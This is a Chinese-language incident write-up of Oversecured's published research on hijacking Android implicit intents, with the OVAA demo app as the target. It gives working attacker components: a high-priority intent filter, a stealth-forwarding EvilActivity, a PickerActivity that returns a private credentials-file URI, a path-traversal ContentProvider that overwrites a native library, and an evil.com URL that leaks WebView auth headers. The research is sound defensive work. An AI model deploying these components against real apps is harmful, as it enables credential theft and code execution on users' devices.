# [事件] Android隐式Intent劫持与活动选择器优先级欺骗（Oversecured）

* **攻击类型**：高危权限诱导与跨应用通信劫持 · 隐式 Intent 广播截获、活动选择器（Activity Chooser）优先级抢占及 `startActivityForResult()` 返回 URI 诱导窃密/覆写
* **活跃时间与地区**：2020 年 10 月 22 日公开披露 · 全球 · Oversecured 在安全审计与千万级下载量真实商业应用中频繁发现此类漏洞，并以公开靶场应用 OVAA（Oversecured Vulnerable Android App）完整演示三大利用场景
* **涉事软件与样本**：
  * **实证靶场与案例应用**：OVAA（`oversecured.ovaa`，`oversecured/ovaa/activities/MainActivity.java`、`oversecured/ovaa/utils/FileUtils.java`、`org/apache/commons/io/IOUtils.java`）、TikTok（文章提及任意 Content Provider 访问在真实案例中曾导致任意代码执行）及示例金融/通讯应用包名 `com.victim`
  * **恶意组件与权限**：攻击组件 `.EvilReceiver`（`BroadcastReceiver`）、`.EvilActivity`、`.PickerActivity`、`com.attacker.evil`（`.EvilContentProvider`）；高危诱导与连带权限 `android.permission.READ_EXTERNAL_STORAGE`
  * **关键隐式动作（Actions）**：`"oversecured.ovaa.action.UNPROTECTED_CREDENTIALS_DATA"`、`"com.victim.messenger.IN_APP_MESSAGE"`、`"com.victim.ADD_CARD_ACTION"`、`"com.victim.PICK_ARTICLE"`、`android.intent.action.PICK`、`android.intent.action.GET_CONTENT`、`android.media.action.IMAGE_CAPTURE`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：清单抢注与高优先级选择器占位准备

* **行为序列与强迫交互**：
  1. 攻击者通过分析目标应用（如即时通讯、银行或文件处理客户端）清单或代码，识别出其使用未指定接收包名与类名的**隐式 Intent**（通过 `sendBroadcast()`、`startActivity()`、`startActivityForResult()` 等调用）。
  2. 攻击者在同机安装的恶意应用 `AndroidManifest.xml` 中注册与目标一致的 `<intent-filter>`：针对广播场景注册 `.EvilReceiver` 监听 `"com.victim.messenger.IN_APP_MESSAGE"`；针对 Activity 场景注册 `.EvilActivity` 或 `.PickerActivity` 匹配 `"com.victim.ADD_CARD_ACTION"`、`"com.victim.PICK_ARTICLE"` 或标准系统动作 `android.intent.action.PICK`（声明 `mimeType="*/*"` 与 `mimeType="image/*"`）。
  3. 为在系统弹出“活动选择器（Activity Chooser，类似分享菜单的多应用列表）”时诱导用户误点，攻击者在 `<intent-filter>` 中显式配置超高优先级属性 **`android:priority="999"`**，使恶意应用强行排在列表前端或优先被动态分辨率循环选中。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 2：无感广播窃听与选择器抢占诱导

* **行为序列与强迫交互**：
  1. **隐式广播静默截获（零交互）**：当通讯应用或 OVAA `MainActivity.java` 点击事件触发隐式 `sendBroadcast()` 发送敏感数据（如 OVAA 中的 `"oversecured.ovaa.action.UNPROTECTED_CREDENTIALS_DATA"` 携带 `loginUtils.getLoginData()`，或消息应用广播 `"from"` 与 `"text"`）时，Android 系统会将该广播投递给设备上所有匹配的接收器，恶意应用 `.EvilReceiver.onReceive()` 直接静默读取并外传至远程服务器。
  2. **动态解析免交互截获**：若目标应用为避免弹出选择器而调用 `getPackageManager().queryIntentActivities(intent, 0)` 遍历首个 `ResolveInfo` 并自动调用 `setClassName()` 启动，攻击者组件因声明高优先级会直接无需任何用户点击即可自动承接该 Intent。
  3. **活动选择器（Activity Chooser）交互诱骗**：当银行应用使用隐式 Intent `"com.victim.ADD_CARD_ACTION"` 携带 `"credit_card_number"` 与 `"holder_name"` 调用 `startActivity()` 时，因存在多个匹配组件，系统弹出活动选择器列表；受害者基于日常惯性点击列表靠前位置（受 `android:priority="999"` 操控）或误以为是目标应用自身功能，直接将信用卡敏感参数送入恶意 `.EvilActivity`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 2 实景（报告原图）：Oversecured 静态扫描报告检出 OVAA 应用 MainActivity.java 使用隐式 Intent 发送未受保护的凭据广播](../../assets/report_screenshots/p1_perm/oversecured-com-f89b1cf07c_c4d847c8.png)

#### 阶段 3：透明回传掩盖与 `onActivityResult` 反向投毒

* **行为序列与强迫交互**：
  1. **透明转交掩饰窃密痕迹**：恶意 `.EvilActivity` 在日志或后台窃取 `"credit_card_number"` 与 `"holder_name"` 后，立即调用 `startActivity(getIntent().setComponent(null).setPackage("com.victim")); finish();`，将原始 Intent 原封不动重新定向回真正的目标银行应用，使受害者只感知到一次短暂闪烁便进入正常页面，完全察觉不到数据已中途泄露。
  2. **自定义 `startActivityForResult()` URL 劫持**：当宿主应用调用 `startActivityForResult(new Intent("com.victim.PICK_ARTICLE"), 1)` 并在 `onActivityResult` 中直接执行 `webView.loadUrl(data.getStringExtra("picked_url"), getAuthHeaders())` 时，恶意 `.EvilActivity` 抢先通过 `setResult(-1, new Intent().putExtra("picked_url", "http://evil.com/"))` 返回恶意 URL，诱使宿主 WebView 携带内部认证请求头 `getAuthHeaders()` 访问攻击者服务器。
  3. **标准系统选择器 `ACTION_PICK` 触发反向 URI 投毒**：当 OVAA 等应用为选择图片或文件调用 `startActivityForResult(new Intent("android.intent.action.PICK"), 1001/1337)` 时，系统弹出应用选择器；受害者点选伪装在列表中的恶意 `.PickerActivity` 后，攻击者并不返回用户相册图片，而是构造恶意文件或 Content Provider URI 回传至宿主的 `onActivityResult`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 3 实景（报告原图）：Oversecured 静态扫描报告检出 OVAA 应用 MainActivity.java 与 FileUtils.java 在 ACTION_PICK 回调中直接拷贝返回 URI 致任意文件窃取风险](../../assets/report_screenshots/p1_perm/oversecured-com-f89b1cf07c_90560a64.png)

#### 阶段 4：宿主私有数据库窃取与路径遍历任意文件覆写（RCE）

* **行为序列与强迫交互**：
  1. **攻击场景 A——借助宿主之手窃取宿主私有文件**：因为大多数网络库无法直接上传 `ContentResolver` 返回的 `InputStream`，宿主应用（如 OVAA `FileUtils.copyToCache()`）在 `onActivityResult` 中会自动将返回的 `Uri` 拷贝到外部缓存目录 `getExternalCacheDir()` 下的临时文件（如 `temp` 或时间戳文件）。恶意 `.PickerActivity` 通过 `setResult(-1, new Intent().setData(Uri.parse("file:///data/data/com.victim/databases/credentials")))` 返回宿主自身私有凭据库路径；宿主应用在自身权限上下文中顺利打开该私有文件并将其自动复制到共享 SD 卡缓存，随后设备中任何持有 `android.permission.READ_EXTERNAL_STORAGE` 权限的恶意应用即可直接读取该凭据库。
  2. **攻击场景 B——目录遍历（Path Traversal）覆写内部原生库实现任意代码执行**：若宿主应用同时支持 `"content"` Scheme 并通过查询 `MediaStore.MediaColumns.DISPLAY_NAME` 拼接生成内部缓存路径 `new File(getCacheDir(), getFileName(pickedUri))`，恶意 `.PickerActivity` 返回指向自家导出的 `EvilContentProvider`（`com.attacker.evil`）的 `content://` URI。
  3. 当宿主回调 `getContentResolver().query()` 请求 `_display_name` 时，`EvilContentProvider.query()` 返回路径遍历文件名 **`"../lib-main/lib.so"`**，同时 `EvilContentProvider.openFile()` 返回恶意载荷 `/data/data/com.attacker/fakelib.so`。宿主调用 `copy()` 后直接跳出 `/data/data/com.victim/cache/` 限制，将自身私有目录下的 `/data/data/com.victim/lib-main/lib.so` 覆写为攻击者恶意 SO；当宿主加载该原生库时即在受害者应用上下文中触发任意代码执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **广播与隐式 Activity 劫持及无感回转（`AndroidManifest.xml` & `EvilActivity.java`）**：
   ```xml
   <activity android:name=".EvilActivity">
       <intent-filter android:priority="999">
           <action android:name="com.victim.ADD_CARD_ACTION" />
           <category android:name="android.intent.category.DEFAULT" />
       </intent-filter>
   </activity>
   ```
   ```java
   // 窃取参数后立刻重指向原应用以隐藏劫持痕迹
   startActivity(getIntent()
       .setComponent(null)
       .setPackage("com.victim"));
   finish();
   ```
2. **OVAA 隐式广播与 `ACTION_PICK` 拷贝脆弱实现（`MainActivity.java` & `FileUtils.java`）**：
   * `MainActivity.java` 第 33-35 行发送隐式广播 `"oversecured.ovaa.action.UNPROTECTED_CREDENTIALS_DATA"`，直接将 `loginUtils.getLoginData()` 置入 `"payload"`。
   * `MainActivity.java` 第 26-28 行与第 50-54 行调用 `startActivityForResult(pickerIntent, 1001)` 后，直接将 `data.getData()` 传入 `FileUtils.copyToCache(this, data.getData())`，通过 `openInputStream(uri)` 拷贝至 `getExternalCacheDir()`。
3. **利用 `ACTION_PICK` 回传私有文件路径实现跨边界窃密（`PickerActivity.java`）**：
   ```java
   setResult(-1, new Intent().setData(
       Uri.parse("file:///data/data/com.victim/databases/credentials")
   ));
   finish();
   ```
4. **构造恶意 `ContentProvider` 实施目录遍历覆写原生 SO 库（`EvilContentProvider.java`）**：
   ```xml
   <activity android:name=".PickerActivity">
       <intent-filter android:priority="999">
           <action android:name="android.intent.action.PICK" />
           <category android:name="android.intent.category.DEFAULT" />
           <data android:mimeType="*/*" />
           <data android:mimeType="image/*" />
       </intent-filter>
   </activity>
   <provider android:name=".EvilContentProvider"
       android:authorities="com.attacker.evil"
       android:enabled="true"
       android:exported="true" />
   ```
   ```java
   public Cursor query(Uri uri, String[] projection, String selection,
                       String[] selectionArgs, String sortOrder) {
       MatrixCursor matrixCursor = new MatrixCursor(new String[]{"_display_name"});
       matrixCursor.addRow(new Object[]{"../lib-main/lib.so"});
       return matrixCursor;
   }

   public ParcelFileDescriptor openFile(Uri uri, String mode) throws FileNotFoundException {
       return ParcelFileDescriptor.open(
           new File("/data/data/com.attacker/fakelib.so"),
           ParcelFileDescriptor.MODE_READ_ONLY
       );
   }
   ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Oversecured (2020-10-22) — Interception of Android Implicit Intents](https://oversecured.com/blog/interception-of-android-implicit-intents)
